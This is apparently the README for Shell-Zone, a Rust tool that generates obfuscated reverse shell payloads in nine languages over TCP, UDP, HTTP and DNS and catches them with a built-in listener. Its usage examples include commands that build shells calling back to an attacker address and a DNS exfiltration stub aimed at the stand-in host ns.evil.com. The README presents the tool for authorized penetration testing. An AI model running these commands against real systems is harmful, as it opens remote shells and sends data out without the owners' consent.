<p align="center">
  <img src="assets/banner.svg" alt="Shell-Zone Banner" width="800" />
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Rust-1.70%2B-orange?logo=rust&logoColor=white" alt="Rust" />
  <img src="https://img.shields.io/badge/License-MIT-green" alt="MIT License" />
  <img src="https://img.shields.io/badge/Platform-Windows%20%7C%20Linux%20%7C%20macOS-blue" alt="Cross-Platform" />
  <img src="https://img.shields.io/badge/Shells-TCP%20%7C%20UDP%20%7C%20HTTP%20%7C%20DNS-red" alt="Protocols" />
</p>

<h3 align="center">Multi-Protocol Reverse Shell Toolkit in Rust</h3>

> [!WARNING]
> **This tool is for authorized security testing and educational purposes only.**
> Unauthorized access to computer systems is illegal and punishable by law. Only use Shell-Zone on systems you own or have explicit written permission to test. The author assumes no liability for misuse of this software.

---

## Overview

Shell-Zone is a multi-protocol reverse shell generator and listener rewritten from PowerShell to Rust. It generates ready-to-use reverse shell payloads across 9 languages and 4 protocols, with built-in encoding, obfuscation, and a catch listener — all from a single statically-compiled binary.

## Shell Types

| Protocol | Description | Stealth | Interactivity |
|----------|-------------|---------|---------------|
| **TCP** | Full-duplex interactive shell over raw TCP | Low | Full PTY |
| **UDP** | Connectionless shell over UDP datagrams | Medium | Half-duplex |
| **HTTP/S** | Polling-based reverse shell over HTTP | High | Command-response |
| **DNS** | DNS tunneling payload stub (TXT/subdomain exfil) | Very High | Command-response |

## Supported Languages

| Language | Windows | Linux | macOS | Protocols |
|----------|---------|-------|-------|-----------|
| Bash | - | Y | Y | TCP, UDP, HTTP |
| Python | Y | Y | Y | TCP, UDP, HTTP, DNS |
| PowerShell | Y | - | - | TCP, UDP, HTTP, DNS |
| Perl | - | Y | Y | TCP |
| Ruby | - | Y | Y | TCP |
| Netcat | - | Y | Y | TCP, UDP |
| PHP | Y | Y | Y | TCP, UDP, HTTP |
| Lua | - | Y | Y | TCP |
| Rust (src) | Y | Y | Y | TCP |

## Features

- **9 shell languages** — Bash, Python, PowerShell, Perl, Ruby, Netcat, PHP, Lua, Rust source
- **4 protocols** — TCP, UDP, HTTP/S polling, DNS tunneling stubs
- **3 target OSes** — Windows, Linux, macOS with OS-appropriate payloads
- **4 output formats** — Raw, Base64, Hex, URL-encoded
- **Payload obfuscation** — Language-aware obfuscation (EncodedCommand for PS, base64 wrappers, variable randomization)
- **Built-in listener** — TCP and UDP catch handlers with interactive I/O
- **Encoder CLI** — Standalone encode/decode for any payload or file
- **Single binary** — No runtime dependencies, compiles to one static executable
- **Cross-platform build** — The generator itself runs on any OS with a Rust toolchain

## Quick Start

```bash
# Clone and build
git clone https://github.com/jennofrie/Shell-Zone.git
cd Shell-Zone
cargo build --release

# Generate a basic TCP reverse shell (bash, linux)
./target/release/shell-zone generate -H 10.0.0.1 -p 4444

# Start a listener to catch the shell
./target/release/shell-zone listen -p 4444
```

## Usage

### Generate Payloads

```bash
# TCP bash reverse shell for Linux (default)
shell-zone generate -H 10.0.0.1 -p 4444

# PowerShell reverse shell for Windows, base64 encoded
shell-zone generate -H 10.0.0.1 -p 4444 -l powershell --os windows -f base64

# Python HTTP polling shell with obfuscation, save to file
shell-zone generate -H 10.0.0.1 -p 8080 -t http -l python --obfuscate -O payload.py

# DNS tunneling stub (Python)
shell-zone generate -H ns.evil.com -p 53 -t dns -l python

# UDP netcat shell, hex encoded
shell-zone generate -H 10.0.0.1 -p 5555 -t udp -l netcat -f hex

# Obfuscated PowerShell TCP shell (uses -EncodedCommand)
shell-zone generate -H 10.0.0.1 -p 4444 -l powershell --os windows --obfuscate

# Rust source code shell (compile on target)
shell-zone generate -H 10.0.0.1 -p 4444 -l rustlang --os linux
```

### Listener Mode

```bash
# TCP listener on all interfaces
shell-zone listen -p 4444

# TCP listener on specific interface
shell-zone listen -b 192.168.1.100 -p 4444

# UDP listener
shell-zone listen -p 5555 -t udp
```

### Encode / Decode

```bash
# Encode a string to base64
shell-zone encode -i "whoami" -f base64

# Hex encode a payload file
shell-zone encode -i @payload.sh -f hex

# Decode a base64 payload
shell-zone encode -i "d2hvYW1p" -f base64 --decode

# URL-encode a command
shell-zone encode -i "cmd /c dir & whoami" -f url
```

### List Capabilities

```bash
# Show all supported shell types, languages, and formats
shell-zone list
```

## Architecture

```
Shell-Zone/
├── Cargo.toml              # Project manifest and dependencies
├── src/
│   ├── main.rs             # CLI entry point (clap subcommands)
│   ├── shells.rs           # Payload generators (TCP/UDP/HTTP/DNS x Languages)
│   ├── encoder.rs          # Encode/decode (base64, hex, URL)
│   ├── listener.rs         # TCP/UDP catch listeners with interactive I/O
│   └── banner.rs           # ASCII banner display
├── assets/
│   └── banner.svg          # Project banner
├── LICENSE                 # MIT License
├── CLAUDE.md               # AI assistant context
└── README.md               # This file
```

### Module Responsibilities

| Module | Purpose |
|--------|---------|
| `main.rs` | CLI argument parsing via clap derive, command dispatch, output handling |
| `shells.rs` | All payload generation logic — maps (protocol, OS, language) to shell code |
| `encoder.rs` | Format conversion — raw, base64, hex, URL encoding with roundtrip decode |
| `listener.rs` | Network listeners — accepts connections, provides interactive stdin/stdout relay |
| `banner.rs` | ASCII art banner for terminal display |

## Dependencies

| Crate | Purpose |
|-------|---------|
| `clap` | CLI argument parsing with derive macros |
| `base64` | Base64 encoding/decoding |
| `hex` | Hexadecimal encoding/decoding |
| `urlencoding` | URL percent-encoding |
| `colored` | Terminal color output |
| `rand` | Variable name randomization for obfuscation |
| `chrono` | Timestamp formatting |

## Legal

This software is provided for **authorized penetration testing** and **educational purposes only**. By using this tool, you agree that:

1. You have explicit written authorization to test the target systems
2. You will not use this tool for unauthorized access
3. You accept full responsibility for your actions
4. The author bears no liability for any misuse

Unauthorized computer access violates laws including but not limited to the Computer Fraud and Abuse Act (CFAA), Computer Misuse Act, and equivalent legislation in your jurisdiction.

## License

[MIT](LICENSE)

## Author

**Jennofrie Daguil**
